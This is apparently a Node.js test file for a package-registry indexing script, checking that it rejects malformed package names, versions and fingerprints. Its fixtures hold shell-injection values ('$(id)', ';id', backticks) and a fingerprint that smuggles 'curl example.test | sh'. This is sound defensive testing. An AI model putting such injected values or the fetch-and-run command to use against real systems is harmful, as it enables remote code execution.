import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { zip } from '../src/app/core/archive/zip.testing.ts';

const script = fileURLToPath(new URL('build-registry-index.mjs', import.meta.url));
const work = mkdtempSync(join(tmpdir(), 'vela-index-'));
after(() => rmSync(work, { recursive: true }));

/** Runs the script on a registry with one archive, and returns what it says about it. */
async function index(manifest, feed = {}) {
  const registry = join(mkdtempSync(join(work, 'case-')), 'registry');
  mkdirSync(join(registry, 'packages'), { recursive: true });
  mkdirSync(join(registry, 'v3'));
  writeFileSync(join(registry, 'feed.json'), JSON.stringify(feed));
  if (manifest) {
    const archive = await zip({ 'vpkg.json': JSON.stringify(manifest), 'vela.toml': '[package]\n' });
    writeFileSync(join(registry, 'packages', 'a.vpkg'), Buffer.from(await archive.arrayBuffer()));
  }
  const { status, stderr } = spawnSync(process.execPath, [script, registry], { encoding: 'utf8' });
  return { status, stderr };
}

for (const manifest of [
  { name: 'acme.$(id)', version: '1.0.0' },
  { name: 'acme.math', version: '1.0.0;id' },
  { name: 'acme.math`id`', version: '1.0.0' },
  { version: '1.0.0' },
  { name: 'acme.math', version: null },
]) {
  test(`refuses ${JSON.stringify(manifest)}`, async () => {
    const { status, stderr } = await index(manifest);
    assert.equal(status, 1);
    assert.match(stderr, /registry\/packages\/a\.vpkg: .* is not a valid package name and version/);
  });
}

test('refuses a fingerprint that is not a hash', async () => {
  const { status, stderr } = await index(null, { rootFingerprint: 'ab12; curl example.test | sh' });
  assert.equal(status, 1);
  assert.match(stderr, /rootFingerprint must have 64 lowercase hexadecimal digits/);
});

test('goes on to the other rules when the name and the version are valid', async () => {
  const { status, stderr } = await index({ name: 'acme.math', version: '1.0.0' });
  assert.equal(status, 1);
  assert.match(stderr, /the archive says acme\.math 1\.0\.0, so it must be registry\/packages\/acme\.math\/1\.0\.0\/acme\.math\.1\.0\.0\.vpkg/);
});
